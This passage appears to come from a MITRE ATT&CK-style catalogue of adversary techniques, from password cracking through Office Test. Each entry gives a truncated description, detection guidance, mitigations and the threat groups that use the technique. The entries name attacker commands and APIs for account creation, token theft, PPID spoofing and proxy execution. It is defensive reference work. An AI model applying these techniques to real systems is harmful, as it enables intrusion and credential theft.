Adversaries may use password cracking to attempt to recover usable credentials, such as plaintext passwords, when credential material such as password hashes are obtained. OS Credential Dumping can be used to obtain password hashes, this may only get an adversary so far when Pass the Hash is not an option. Further, adversaries may leverage Data from Configuration Repository in order to obtain hashed credentials for network devices. Techniques to systematically guess the passwords used to compute hashes are available, or the adversary may use a pre-computed rainbow table to crack hashes. Cracking hashes is usually done on adversary-controlled systems outside of the target network. The resulti
Detection: Post-Credential Dump Password Cracking Detection via Suspicious File Access and Hash Analysis Tools - Use of hash-cracking tools (e.g., John the Ripper, Hashcat) after credential dumping, combined with high CPU usage or GPU invocation via unsigned binaries accessing password hash files
Mitigations: Password Policies; Multi-factor Authentication
Used by: APT3, Dragonfly, FIN6, Salt Typhoon

### T1110.003 Password Spraying
Tactics: credential-access. Platforms: Containers, ESXi, IaaS, Identity Provider, Linux, Network Devices, Office Suite, SaaS, Windows, macOS.
Adversaries may use a single or small list of commonly used passwords against many different accounts to attempt to acquire valid account credentials. Password spraying uses one password (e.g. 'Password01'), or a small list of commonly used passwords, that may match the complexity policy of the domain. Logins are attempted with that password against many different accounts on a network to avoid account lockouts that would normally occur when brute forcing a single account with many passwords. Typically, management services over commonly used ports are used when password spraying. Commonly targeted services include the following: * SSH (22/TCP) * Telnet (23/TCP) * FTP (21/TCP) * NetBIOS / SMB
Detection: Distributed Password Spraying via Authentication Failures Across Multiple Accounts - A high volume of authentication failures using a single password (or small set) across many different user accounts within a defined time window
Mitigations: Multi-factor Authentication; Password Policies; Account Use Policies
Used by: APT28, APT29, APT33, Agrius, Chimera, Ember Bear

### T1110.004 Credential Stuffing
Tactics: credential-access. Platforms: Containers, ESXi, IaaS, Identity Provider, Linux, macOS, Network Devices, Office Suite, SaaS, Windows.
Adversaries may use credentials obtained from breach dumps of unrelated accounts to gain access to target accounts through credential overlap. Occasionally, large numbers of username and password pairs are dumped online when a website or service is compromised and the user account credentials accessed. The information may be useful to an adversary attempting to compromise accounts by taking advantage of the tendency for users to use the same passwords across personal and business accounts. Credential stuffing is a risky option because it could cause numerous authentication failures and account lockouts, depending on the organization's login failure policies. Typically, management services ov
Detection: Credential Stuffing Detection via Reused Breached Credentials Across Services - Multiple failed authentication attempts using distinct username/password pairs from a single IP address or session within a short time window, targeting common services like RDP or SMB
Mitigations: Account Use Policies; Password Policies; User Account Management; Multi-factor Authentication
Used by: Chimera, VOID MANTICORE

### T1111 Multi-Factor Authentication Interception
Tactics: credential-access. Platforms: Linux, macOS, Windows.
Adversaries may target multi-factor authentication (MFA) mechanisms, (i.e., smart cards, token generators, etc.) to gain access to credentials that can be used to access systems, services, and network resources. Use of MFA is recommended and provides a higher level of security than usernames and passwords alone, but organizations should be aware of techniques that could be used to intercept and bypass these security mechanisms. If a smart card is used for multi-factor authentication, then a keylogger will need to be used to obtain the password associated with a smart card during normal use. With both an inserted card and access to the smart card password, an adversary can connect to a networ
Detection: Detection Strategy for MFA Interception via Input Capture and Smart Card Proxying - Behavior chain involving unexpected API calls to capture keyboard input, driver loads for keyloggers, or remote use of smart card authentication via logon sessions not initiated by local user interaction
Mitigations: User Training
Used by: APT42, Chimera, Kimsuky, LAPSUS$

### T1112 Modify Registry
Tactics: defense-impairment, persistence. Platforms: Windows.
Adversaries may interact with the Windows Registry as part of a variety of other techniques to aid in defense evasion, persistence, and execution. Access to specific areas of the Registry depends on account permissions, with some keys requiring administrator-level access. The built-in Windows command-line utility Reg may be used for local or remote Registry modification. Other tools, such as remote access tools, may also contain functionality to interact with the Registry through the Windows API. The Registry may be modified in order to hide configuration information or malicious payloads via Obfuscated Files or Information. The Registry may also be modified to impair defenses, such as by en
Detection: Behavior-Based Registry Modification Detection on Windows - Behavior chain involving abnormal registry modifications via CLI, PowerShell, WMI, or direct API calls, especially targeting persistence, privilege escalation, or defense evasion keys, potentially followed by service restart or process exec
Mitigations: Restrict Registry Permissions
Used by: APT19, APT32, APT38, APT41, APT42, Aquatic Panda

### T1113 Screen Capture
Tactics: collection. Platforms: Linux, macOS, Windows.
Adversaries may attempt to take screen captures of the desktop to gather information over the course of an operation. Screen capturing functionality may be included as a feature of a remote access tool used in post-compromise operations. Taking a screenshot is also typically possible through native utilities or API calls, such as `CopyFromScreen`, `xwd`, or `screencapture`.
Detection: Detect Screen Capture via Commands and API Calls - Unusual use of screen capture APIs (e.g., CopyFromScreen) or command-line tools to write image files to disk.
Used by: APT28, APT39, APT42, BRONZE BUTLER, Dark Caracal, Dragonfly

### T1114 Email Collection
Tactics: collection. Platforms: Windows, macOS, Linux, Office Suite.
Adversaries may target user email to collect sensitive information. Emails may contain sensitive data, including trade secrets or personal information, that can prove valuable to adversaries. Emails may also contain details of ongoing incident response operations, which may allow adversaries to adjust their techniques in order to maintain persistence or evade defenses. Adversaries can collect or forward email from mail servers or clients.
Detection: Email Collection via Local Email Access and Auto-Forwarding Behavior - Correlates creation of email forwarding rules or header anomalies (e.g., X-MS-Exchange-Organization-AutoForwarded) with suspicious process execution, file access of .pst/.ost files, and network connections to external SMTP servers.
Mitigations: Multi-factor Authentication; Out-of-Band Communications Channel; Encrypt Sensitive Information; Audit
Used by: Ember Bear, Magic Hound, Scattered Spider, Silent Librarian

### T1114.001 Local Email Collection
Tactics: collection. Platforms: Windows.
Adversaries may target user email on local systems to collect sensitive information. Files containing email data can be acquired from a user’s local system, such as Outlook storage or cache files. Outlook stores data locally in offline data files with an extension of .ost. Outlook 2010 and later supports .ost file sizes up to 50GB, while earlier versions of Outlook support up to 20GB. IMAP accounts in Outlook 2013 (and earlier) and POP accounts use Outlook Data Files (.pst) as opposed to .ost, whereas IMAP accounts in Outlook 2016 (and later) use .ost files. Both types of Outlook data files are typically stored in `C:\Users\<username>\Documents\Outlook Files` or `C:\Users\<username>\AppData\
Detection: Detect Local Email Collection via Outlook Data File Access and Command Line Tooling - Detection focuses on processes that attempt to locate, access, or exfiltrate local Outlook data files (.pst/.ost) using file system access, native Windows utilities (e.g., PowerShell, WMI), or remote access tools with file browsing capabili
Mitigations: Out-of-Band Communications Channel; Encrypt Sensitive Information
Used by: APT1, Chimera, Magic Hound, MirrorFace, NIMBUS MANTICORE, RedCurl

### T1114.002 Remote Email Collection
Tactics: collection. Platforms: Office Suite, Windows.
Adversaries may target an Exchange server, Office 365, or Google Workspace to collect sensitive information. Adversaries may leverage a user's credentials and interact directly with the Exchange server to acquire information from within a network. Adversaries may also access externally facing Exchange services, Office 365, or Google Workspace to access email using credentials or access tokens. Tools such as MailSniper can be used to automate searches for specific keywords.
Detection: Detect Remote Email Collection via Abnormal Login and Programmatic Access - Detects adversaries accessing remote mail systems (e.g., Exchange Online, O365) using stolen credentials or OAuth tokens, followed by scripted access to mailbox contents via PowerShell, AADInternals, or unattended API queries. Detection foc
Mitigations: Out-of-Band Communications Channel; Encrypt Sensitive Information; Multi-factor Authentication
Used by: APT1, APT28, APT29, Chimera, Dragonfly, FIN4

### T1114.003 Email Forwarding Rule
Tactics: collection. Platforms: Linux, macOS, Office Suite, Windows.
Adversaries may set up email forwarding rules to collect sensitive information. Adversaries may abuse email forwarding rules to monitor the activities of a victim, steal information, and further gain intelligence on the victim or the victim’s organization to use as part of further exploits or operations. Furthermore, email forwarding rules can allow adversaries to maintain persistent access to victim's emails even after compromised credentials are reset by administrators. Most email clients allow users to create inbox rules for various email functions, including forwarding to a different recipient. These rules may be created through a local email application, a web interface, or by command-l
Detection: Email Forwarding Rule Abuse Detection Across Platforms - Creation of inbox rules via PowerShell (New-InboxRule) or transport rules using Exchange cmdlets. Correlates user behavior, cmdlet usage, and rule properties.
Mitigations: Disable or Remove Feature or Program; Encrypt Sensitive Information; Audit; Out-of-Band Communications Channel
Used by: Kimsuky, LAPSUS$, Scattered Spider, Silent Librarian, Star Blizzard

### T1115 Clipboard Data
Tactics: collection. Platforms: Linux, macOS, Windows.
Adversaries may collect data stored in the clipboard from users copying information within or between applications. For example, on Windows adversaries can access clipboard data by using `clip.exe` or `Get-Clipboard`. Additionally, adversaries may monitor then replace users’ clipboard with their data (e.g., Transmitted Data Manipulation). macOS and Linux also have commands, such as `pbpaste`, to grab clipboard contents.
Detection: Clipboard Data Access with Anomalous Context - Detection of clipboard access via OS utilities (e.g., clip.exe, Get-Clipboard) by non-interactive or abnormal parent processes, potentially chained with staging or exfiltration commands.
Used by: APT38, APT39, Kimsuky, OilRig

### T1119 Automated Collection
Tactics: collection. Platforms: IaaS, Linux, macOS, Office Suite, SaaS, Windows.
Once established within a system or network, an adversary may use automated techniques for collecting internal data. Methods for performing this technique could include use of a Command and Scripting Interpreter to search for and copy information fitting set criteria such as file type, location, or name at specific time intervals. In cloud-based environments, adversaries may also use cloud APIs, data pipelines, command line interfaces, or extract, transform, and load (ETL) services to automatically collect data. This functionality could also be built into remote access tools. This technique may incorporate use of other techniques such as File and Directory Discovery and Lateral Tool Transfer
Detection: Automated File and API Collection Detection Across Platforms - Automated execution of native utilities and scripts to discover, enumerate, and exfiltrate files and clipboard content. Focus is on detecting repeated file access, scripting engine use, and use of command-line utilities commonly leveraged b
Mitigations: Remote Data Storage; Encrypt Sensitive Information
Used by: APT1, APT28, Agrius, Chimera, Confucius, Ember Bear

### T1120 Peripheral Device Discovery
Tactics: discovery. Platforms: Linux, macOS, Windows.
Adversaries may attempt to gather information about attached peripheral devices and components connected to a computer system. Peripheral devices could include auxiliary resources that support a variety of functionalities such as keyboards, printers, cameras, smart card readers, or removable storage. The information may be used to enhance their awareness of the system and network environment or may be used for further actions.
Detection: Peripheral Device Enumeration via System Utilities and API Calls - Suspicious enumeration of attached peripherals via WMI, PowerShell, or low-level API calls potentially chained with removable device interactions.
Used by: APT28, APT37, BackdoorDiplomacy, Equation, Gamaredon Group, OilRig

### T1123 Audio Capture
Tactics: collection. Platforms: Linux, macOS, Windows.
An adversary can leverage a computer's peripheral devices (e.g., microphones and webcams) or applications (e.g., voice and video call services) to capture audio recordings for the purpose of listening into sensitive conversations to gather information. Malware or scripts may be used to interact with the devices through an available API provided by the operating system or an application to capture audio. Audio files may be written to disk and exfiltrated later.
Detection: Behavioral Detection Strategy for T1123 Audio Capture Across Windows, Linux, macOS - Unusual or unauthorized processes accessing microphone APIs (e.g., winmm.dll, avrt.dll) followed by audio file writes to user-accessible or temp directories.
Used by: APT37, VOID MANTICORE

### T1124 System Time Discovery
Tactics: discovery. Platforms: ESXi, Linux, macOS, Network Devices, Windows.
An adversary may gather the system time and/or time zone settings from a local or remote system. The system time is set and stored by services, such as the Windows Time Service on Windows or `systemsetup` on macOS. These time settings may also be synchronized between systems and services in an enterprise network, typically accomplished with a network time server within a domain. System time information may be gathered in a number of ways, such as with Net on Windows by performing `net time \\hostname` to gather the system time on a remote system. The victim's time zone may also be inferred from the current system time or gathered by using `w32tm /tz`. In addition, adversaries can discover de
Detection: Behavior-chain, platform-aware detection strategy for T1124 System Time Discovery - Untrusted or unusual process/script (cmd.exe, powershell.exe, w32tm.exe, net.exe, custom binaries) queries system time/timezone (e.g., w32tm /tz, net time \\host, Get-TimeZone, GetTickCount API) and (optionally) is followed within a short w
Used by: APT38, BRONZE BUTLER, CURIUM, Chimera, Darkhotel, FIN7

### T1125 Video Capture
Tactics: collection. Platforms: Linux, macOS, Windows.
An adversary can leverage a computer's peripheral devices (e.g., integrated cameras or webcams) or applications (e.g., video call services) to capture video recordings for the purpose of gathering information. Images may also be captured from devices or applications, potentially in specified intervals, in lieu of video files. Malware or scripts may be used to interact with the devices through an available API provided by the operating system or an application to capture video or images. Video or image files may be written to disk and exfiltrated later. This technique differs from Screen Capture due to use of specific devices or applications for video recording rather than capturing the victi
Detection: Behavior-chain, platform-aware detection strategy for T1125 Video Capture - A non-standard process (or script-hosted process) loads camera/video-capture libraries (e.g., avicap32.dll, mf.dll, ksproxy.ax), opens the Camera Frame Server/device, writes video/image artifacts (e.g., .mp4/.avi/.yuv) to unusual locations,
Used by: Ember Bear, FIN7, Silence, VOID MANTICORE

### T1127 Trusted Developer Utilities Proxy Execution
Tactics: stealth, execution. Platforms: Windows.
Adversaries may take advantage of trusted developer utilities to proxy execution of malicious payloads. There are many utilities used for software development related tasks that can be used to execute code in various forms to assist in development, debugging, and reverse engineering. These utilities may often be signed with legitimate certificates that allow them to execute on a system and proxy execution of malicious code through a trusted process that effectively bypasses application control solutions. Smart App Control is a feature of Windows that blocks applications it considers potentially malicious from running by verifying unsigned applications against a known safe list from a Microso
Detection: Behavior-chain, platform-aware detection strategy for T1127 Trusted Developer Utilities Proxy Execution (Windows) - A trusted/signed developer utility (parent) is executed in a non-developer context and (a) spawns suspicious children (e.g., powershell.exe, cmd.exe, rundll32.exe, regsvr32.exe, wscript.exe), (b) loads unsigned/user-writable DLLs, (c) write
Mitigations: Execution Prevention; Restrict Web-Based Content; Disable or Remove Feature or Program

### T1127.001 MSBuild
Tactics: stealth, execution. Platforms: Windows.
Adversaries may use MSBuild to proxy execution of code through a trusted Windows utility. MSBuild.exe (Microsoft Build Engine) is a software build platform used by Visual Studio. It handles XML formatted project files that define requirements for loading and building various platforms and configurations. Adversaries can abuse MSBuild to proxy execution of malicious code. The inline task capability of MSBuild that was introduced in .NET version 4 allows for C# or Visual Basic code to be inserted into an XML project file. MSBuild will compile and execute the inline task. MSBuild.exe is a signed Microsoft binary, so when it is used this way it can execute arbitrary code and bypass application c
Detection: Behavior-chain detection strategy for T1127.001 Trusted Developer Utilities Proxy Execution: MSBuild (Windows) - MSBuild.exe is invoked outside expected developer/build contexts or with anomalous arguments (e.g., non-canonical paths, remote shares, Base64/obfuscated property values). Within a short window, it (a) spawns high-risk LOLBins/script interp
Mitigations: Disable or Remove Feature or Program; Execution Prevention

### T1127.002 ClickOnce
Tactics: stealth, execution. Platforms: Windows.
Adversaries may use ClickOnce applications (.appref-ms and .application files) to proxy execution of code through a trusted Windows utility. ClickOnce is a deployment that enables a user to create self-updating Windows-based .NET applications (i.e., .XBAP, .EXE, or .DLL) that install and run from a file share or web page with minimal user interaction. The application launches as a child process of DFSVC.EXE, which is responsible for installing, launching, and updating the application. Because ClickOnce applications receive only limited permissions, they do not require administrative permissions to install. As such, adversaries may abuse ClickOnce to proxy execution of malicious code without 
Detection: Behavior-chain detection strategy for T1127.002 Trusted Developer Utilities Proxy Execution: ClickOnce (Windows) - Abuse of ClickOnce applications where rundll32.exe invokes dfshim.dll with ShOpenVerbApplication or dfsvc.exe spawns unexpected child processes or loads unsigned modules.
Mitigations: Disable or Remove Feature or Program; Restrict Web-Based Content; Code Signing

### T1127.003 JamPlus
Tactics: stealth, execution. Platforms: Windows.
Adversaries may use `JamPlus` to proxy the execution of a malicious script. `JamPlus` is a build utility tool for code and data build systems. It works with several popular compilers and can be used for generating workspaces in code editors such as Visual Studio. Adversaries may abuse the `JamPlus` build utility to execute malicious scripts via a `.jam` file, which describes the build process and required dependencies. Because the malicious script is executed from a reputable developer tool, it may subvert application control security systems such as Smart App Control.
Detection: Behavior-chain detection strategy for T1127.003 Trusted Developer Utilities Proxy Execution: JamPlus (Windows) - Abuse of JamPlus.exe to launch malicious payloads via crafted .jam files, resulting in abnormal process creation, command execution, or artifact generation outside of standard development workflows.
Mitigations: Execution Prevention; Disable or Remove Feature or Program

### T1129 Shared Modules
Tactics: execution. Platforms: Linux, macOS, Windows.
Adversaries may execute malicious payloads via loading shared modules. Shared modules are executable files that are loaded into processes to provide access to reusable code, such as specific custom functions or invoking OS API functions (i.e., Native API). Adversaries may use this functionality as a way to execute arbitrary payloads on a victim system. For example, adversaries can modularize functionality of their malware into shared objects that perform various functions such as managing C2 network communications or execution of specific actions on objective. The Linux & macOS module loader can load and execute shared objects from arbitrary local paths. This functionality resides in `dlfcn.
Detection: Behavior-chain, platform-aware detection strategy for T1129 Shared Modules - A process (often LOLBin or user-launched program) loads a DLL from a user-writable/UNC/Temp path or unsigned/invalid signer. Within a short window the DLL is (a) newly written to disk, (b) spawned as follow-on execution (rundll32/regsvr32),
Mitigations: Execution Prevention
Used by: Mustang Panda

### T1132 Data Encoding
Tactics: command-and-control. Platforms: ESXi, Linux, macOS, Windows.
Adversaries may encode data to make the content of command and control traffic more difficult to detect. Command and control (C2) information can be encoded using a standard data encoding system. Use of data encoding may adhere to existing protocol specifications and includes use of ASCII, Unicode, Base64, MIME, or other binary-to-text and character encoding systems. Some data encoding systems may also result in data compression, such as gzip.
Detection: Detection Strategy for Data Encoding in C2 Channels - Atypical processes (e.g., powershell.exe, regsvr32.exe) encode large outbound traffic using Base64 or other character encodings; this traffic is sent over uncommon ports or embedded in protocol fields (e.g., HTTP cookies or headers).
Mitigations: Network Intrusion Prevention
Used by: Velvet Ant

### T1132.001 Standard Encoding
Tactics: command-and-control. Platforms: ESXi, Linux, macOS, Windows.
Adversaries may encode data with a standard data encoding system to make the content of command and control traffic more difficult to detect. Command and control (C2) information can be encoded using a standard data encoding system that adheres to existing protocol specifications. Common data encoding schemes include ASCII, Unicode, hexadecimal, Base64, and MIME. Some data encoding systems may also result in data compression, such as gzip.
Detection: Behavior-chain detection for T1132.001 Data Encoding: Standard Encoding (Base64/Hex/MIME) across Windows, Linux, macOS, ESXi - Process invokes a standard encoder (e.g., PowerShell -enc, certutil -encode, base64 via .NET/Invoke-Expression) or emits long Base64/hex literals → shortly followed by outbound network egress with high bytes_out:bytes_in ratio or HTTP heade
Mitigations: Network Intrusion Prevention
Used by: APT19, APT33, APT38, APT42, BRONZE BUTLER, HAFNIUM

### T1132.002 Non-Standard Encoding
Tactics: command-and-control. Platforms: ESXi, Linux, macOS, Windows.
Adversaries may encode data with a non-standard data encoding system to make the content of command and control traffic more difficult to detect. Command and control (C2) information can be encoded using a non-standard data encoding system that diverges from existing protocol specifications. Non-standard data encoding schemes may be based on or related to standard data encoding schemes, such as a modified Base64 encoding for the message body of an HTTP request.
Detection: Behavior-chain detection for T1132.002 Data Encoding: Non-Standard Encoding across Windows, Linux, macOS, ESXi - A process/script constructs or references a custom/alphabet translation table (e.g., 64/85/32+ arbitrary chars, XOR/base-N loops) or emits long high-entropy strings that do NOT validate as standard Base64/Hex → shortly after, the same proce
Mitigations: Network Intrusion Prevention
Used by: Kimsuky

### T1133 External Remote Services
Tactics: persistence, initial-access. Platforms: Containers, Linux, macOS, Windows.
Adversaries may leverage external-facing remote services to initially access and/or persist within a network. Remote services such as VPNs, Citrix, and other access mechanisms allow users to connect to internal enterprise network resources from external locations. There are often remote service gateways that manage connections and credential authentication for these services. Services such as Windows Remote Management and VNC can also be used externally. Access to Valid Accounts to use the service is often a requirement, which could be obtained through credential pharming or by obtaining the credentials from users after compromising the enterprise network. Access to remote services may be us
Detection: Behavior-chain detection for T1133 External Remote Services across Windows, Linux, macOS, Containers - Unusual or unauthorized external remote access attempts (e.g., RDP, VPN, Citrix) → repeated failed logins followed by a successful session from uncommon geolocations or outside business hours → subsequent internal lateral movement or data e
Mitigations: Restrict Web-Based Content; Network Segmentation; Disable or Remove Feature or Program; Limit Access to Resource Over Network; Multi-factor Authentication
Used by: APT-C-36, APT18, APT28, APT29, APT41, Akira

### T1134 Access Token Manipulation
Tactics: stealth, privilege-escalation. Platforms: Windows.
Adversaries may modify access tokens to operate under a different user or system security context to perform actions and bypass access controls. Windows uses access tokens to determine the ownership of a running process. A user can manipulate access tokens to make a running process appear as though it is the child of a different process or belongs to someone other than the user that started the process. When this occurs, the process also takes on the security context associated with the new token. An adversary can use built-in Windows API functions to copy access tokens from existing processes; this is known as token stealing. These tokens can then be applied to an existing process (i.e. Tok
Detection: Behavior-chain detection for T1134 Access Token Manipulation on Windows - Detection of suspicious token manipulation chains: use of token-related APIs (e.g., LogonUser, DuplicateTokenEx) or commands (runas) → spawning of a new process under a different security context (e.g., SYSTEM) → mismatched parent-child pro
Mitigations: User Account Management; Privileged Account Management
Used by: Blue Mockingbird, FIN6, Lotus Blossom

### T1134.001 Token Impersonation/Theft
Tactics: stealth, privilege-escalation. Platforms: Windows.
Adversaries may duplicate then impersonate another user's existing token to escalate privileges and bypass access controls. For example, an adversary can duplicate an existing token using `DuplicateToken` or `DuplicateTokenEx`. The token can then be used with `ImpersonateLoggedOnUser` to allow the calling thread to impersonate a logged on user's security context, or with `SetThreadToken` to assign the impersonated token to a thread. An adversary may perform Token Impersonation/Theft when they have a specific, existing process they want to assign the duplicated token to. For example, this may be useful for when the target user has a non-network logon session on the system. When an adversary w
Detection: Behavior-chain detection for T1134.001 Access Token Manipulation: Token Impersonation/Theft on Windows - Detection of token duplication and impersonation attempts by correlating suspicious command-line executions (e.g., runas) with API calls to DuplicateToken, DuplicateTokenEx, ImpersonateLoggedOnUser, or SetThreadToken. The chain includes the
Mitigations: User Account Management; Privileged Account Management
Used by: APT28, FIN8

### T1134.002 Create Process with Token
Tactics: stealth, privilege-escalation. Platforms: Windows.
Adversaries may create a new process with an existing token to escalate privileges and bypass access controls. Processes can be created with the token and resulting security context of another user using features such as `CreateProcessWithTokenW` and `runas`. Creating processes with a token not associated with the current user may require the credentials of the target user, specific privileges to impersonate that user, or access to the token to be used. For example, the token could be duplicated via Token Impersonation/Theft or created via Make and Impersonate Token before being used to create a process. While this technique is distinct from Token Impersonation/Theft, the techniques can be u
Detection: Behavior-chain detection for T1134.002 Create Process with Token (Windows) - A process (often after stealing/creating a token) calls CreateProcessWithTokenW/CreateProcessAsUserW or uses runas to spawn a **new** process whose security context (SID/LogonId/IntegrityLevel) differs from its parent. Chain: (1) suspicious
Mitigations: Privileged Account Management; User Account Management
Used by: Lazarus Group, Turla

### T1134.003 Make and Impersonate Token
Tactics: stealth, privilege-escalation. Platforms: Windows.
Adversaries may make new tokens and impersonate users to escalate privileges and bypass access controls. For example, if an adversary has a username and password but the user is not logged onto the system the adversary can then create a logon session for the user using the `LogonUser` function. The function will return a copy of the new session's access token and the adversary can use `SetThreadToken` to assign the token to a thread. This behavior is distinct from Token Impersonation/Theft in that this refers to creating a new user token instead of stealing or duplicating an existing one.
Detection: Behavior‑chain detection for T1134.003 Make and Impersonate Token (Windows) - A process creates a brand‑new logon session/token (LogonUser*/LsaLogonUser) and then assigns/impersonates it (SetThreadToken/ImpersonateLoggedOnUser) to run actions under that freshly created security context. Chain: (1) suspicious command 
Mitigations: Privileged Account Management; User Account Management
Used by: BlackByte, FIN13

### T1134.004 Parent PID Spoofing
Tactics: stealth, privilege-escalation. Platforms: Windows.
Adversaries may spoof the parent process identifier (PPID) of a new process to evade process-monitoring defenses or to elevate privileges. New processes are typically spawned directly from their parent, or calling, process unless explicitly specified. One way of explicitly assigning the PPID of a new process is via the `CreateProcess` API call, which supports a parameter that defines the PPID to use. This functionality is used by Windows features such as User Account Control (UAC) to correctly set the PPID after a requested elevated process is spawned by SYSTEM (typically via `svchost.exe` or `consent.exe`) rather than the current user context. Adversaries may abuse these mechanisms to evade
Detection: Behavior-chain detection for T1134.004 Access Token Manipulation: Parent PID Spoofing (Windows) - A process explicitly forges its parent using EXTENDED_STARTUPINFO + PROC_THREAD_ATTRIBUTE_PARENT_PROCESS (UpdateProcThreadAttribute → CreateProcess[A/W]/CreateProcessAsUserW) or other Native API paths, resulting in **mismatched/implausible 

### T1134.005 SID-History Injection
Tactics: stealth, privilege-escalation. Platforms: Windows.
Adversaries may use SID-History Injection to escalate privileges and bypass access controls. The Windows security identifier (SID) is a unique value that identifies a user or group account. SIDs are used by Windows security in both security descriptors and access tokens. An account can hold additional SIDs in the SID-History Active Directory attribute, allowing inter-operable account migration between domains (e.g., all values in SID-History are included in access tokens). With Domain Administrator (or equivalent) rights, harvested or well-known SID values may be inserted into SID-History to enable impersonation of arbitrary users/groups such as Enterprise Administrators. This manipulation m
Detection: Behavior-chain detection for T1134.005 Access Token Manipulation: SID-History Injection (Windows) - Detection of unauthorized modification of Active Directory SID-History attributes to escalate privileges. This chain involves: (1) privileged operations or API calls to DsAddSidHistory or related AD modification functions, (2) observed attr
Mitigations: Active Directory Configuration

### T1135 Network Share Discovery
Tactics: discovery. Platforms: Linux, macOS, Windows.
Adversaries may look for folders and drives shared on remote systems as a means of identifying sources of information to gather as a precursor for Collection and to identify potential systems of interest for Lateral Movement. Networks often contain shared network drives and folders that enable users to access file directories on various systems across a network. File sharing over a Windows network occurs over the SMB protocol. Net can be used to query a remote system for available shared drives using the `net view \\\\remotesystem` command. It can also be used to query shared drives on the local system using `net share`. For macOS, the `sharing -l` command lists all shared points used for sm
Detection: Behavior-chain detection for T1135 Network Share Discovery across Windows, Linux, and macOS - Process or script enumerates network shares via CLI (net view/net share, PowerShell Get-SmbShare/WMI) or OS APIs (NetShareEnum/ srvsvc.NetShareEnumAll RPC) → bursts of outbound SMB/RPC connections (445/139, \\host\IPC$ / srvsvc) to many hos
Mitigations: Operating System Configuration
Used by: APT1, APT32, APT38, APT39, APT41, BlackByte

### T1136 Create Account
Tactics: persistence. Platforms: Windows, IaaS, Linux, macOS, Network Devices, Containers, SaaS, Office Suite, Identity Provider, ESXi.
Adversaries may create an account to maintain access to victim systems. With a sufficient level of access, creating such accounts may be used to establish secondary credentialed access that does not require persistent remote access tools to be deployed on the system. Accounts may be created on the local system or within a domain or cloud tenant. In cloud environments, adversaries may create accounts that only have access to specific services, which can reduce the chance of detection.
Detection: Detection Strategy for T1136 - Create Account across platforms - Adversary uses built-in OS tools or API calls to create local or domain accounts for persistence or lateral movement. Tools such as 'net user', PowerShell, or MMC snap-ins may be used. Detection focuses on Event ID 4720 paired with process 
Mitigations: Network Segmentation; Operating System Configuration; Multi-factor Authentication; Privileged Account Management
Used by: Indrik Spider, Salt Typhoon, Scattered Spider

### T1136.001 Local Account
Tactics: persistence. Platforms: Containers, ESXi, Linux, macOS, Network Devices, Windows.
Adversaries may create a local account to maintain access to victim systems. Local accounts are those configured by an organization for use by users, remote support, services, or for administration on a single system or service. For example, with a sufficient level of access, the Windows `net user /add` command can be used to create a local account. In Linux, the `useradd` command can be used, while on macOS systems, the `dscl -create` command can be used. Local accounts may also be added to network devices, often via common Network Device CLI commands such as `username`, to ESXi servers via `esxcli system account add`, or to Kubernetes clusters using the `kubectl` utility. Adversaries may a
Detection: T1136.001 Detection Strategy - Local Account Creation Across Platforms - Adversary uses built-in tools like 'net user /add', PowerShell, or WMI to create a local user. Sequence: Account creation event (4720) follows process creation of a suspicious executable (e.g., powershell.exe or net.exe).
Mitigations: Multi-factor Authentication; Privileged Account Management
Used by: APT3, APT39, APT41, APT5, Daggerfly, Dragonfly

### T1136.002 Domain Account
Tactics: persistence. Platforms: Linux, macOS, Windows.
Adversaries may create a domain account to maintain access to victim systems. Domain accounts are those managed by Active Directory Domain Services where access and permissions are configured across systems and services that are part of that domain. Domain accounts can cover user, administrator, and service accounts. With a sufficient level of access, the `net user /add /domain` command can be used to create a domain account. Such accounts may be used to establish secondary credentialed access that does not require persistent remote access tools to be deployed on the system.
Detection: T1136.002 Detection Strategy - Domain Account Creation Across Platforms - Adversary uses built-in tools such as 'net user /add /domain' or PowerShell to create a domain user account. The behavior chain includes: (1) suspicious process execution on a domain controller followed by (2) user account creation event (E
Mitigations: Multi-factor Authentication; Operating System Configuration; Network Segmentation; Privileged Account Management
Used by: BlackByte, GALLIUM, HAFNIUM, Medusa Group, Wizard Spider

### T1136.003 Cloud Account
Tactics: persistence. Platforms: IaaS, SaaS, Office Suite, Identity Provider.
Adversaries may create a cloud account to maintain access to victim systems. With a sufficient level of access, such accounts may be used to establish secondary credentialed access that does not require persistent remote access tools to be deployed on the system. In addition to user accounts, cloud accounts may be associated with services. Cloud providers handle the concept of service accounts in different ways. In Azure, service accounts include service principals and managed identities, which can be linked to various resources such as OAuth applications, serverless functions, and virtual machines in order to grant those resources permissions to perform various activities in the environment
Detection: Detection Strategy for T1136.003 - Cloud Account Creation across IaaS, IdP, SaaS, Office - Adversaries create user accounts via identity provider APIs or admin portals (e.g., Azure AD, Okta). These accounts may be assigned elevated privileges or used in chained authentication. Detection monitors Add User activity from suspicious 
Mitigations: Network Segmentation; Multi-factor Authentication; Privileged Account Management
Used by: APT29, LAPSUS$

### T1137 Office Application Startup
Tactics: persistence. Platforms: Windows, Office Suite.
Adversaries may leverage Microsoft Office-based applications for persistence between startups. Microsoft Office is a fairly common application suite on Windows-based operating systems within an enterprise network. There are multiple mechanisms that can be used with Office for persistence when an Office-based application is started; this can include the use of Office Template Macros and add-ins. A variety of features have been discovered in Outlook that can be abused to obtain persistence, such as Outlook rules, forms, and Home Page. These persistence mechanisms can work within Outlook or be used through Office 365.
Detection: Detect Office Startup-Based Persistence via Macros, Forms, and Registry Hooks - Office-based persistence via Office template macros, Outlook forms/rules/homepage, or registry-persistent scripts. Adversary modifies registry keys or Office application directories to load malicious scripts at startup.
Mitigations: Disable or Remove Feature or Program; Behavior Prevention on Endpoint; Update Software; Software Configuration
Used by: APT32, Gamaredon Group

### T1137.001 Office Template Macros
Tactics: persistence. Platforms: Office Suite, Windows.
Adversaries may abuse Microsoft Office templates to obtain persistence on a compromised system. Microsoft Office contains templates that are part of common Office applications and are used to customize styles. The base templates within the application are used each time an application starts. Office Visual Basic for Applications (VBA) macros can be inserted into the base template and used to execute code when the respective Office application starts in order to obtain persistence. Examples for both Word and Excel have been discovered and published. By default, Word has a Normal.dotm template created that can be modified to include a malicious macro. Excel does not have a template file create
Detection: Detect Persistence via Office Template Macro Injection or Registry Hijack - Adversaries inject VBA macros into Office templates such as Normal.dotm or Personal.xlsb or redirect Office template load path via registry key (GlobalDotName) to gain persistence. Template macros trigger execution of malicious code on appl
Mitigations: Behavior Prevention on Endpoint; Disable or Remove Feature or Program
Used by: MuddyWater

### T1137.002 Office Test
Tactics: persistence. Platforms: Windows, Office Suite.
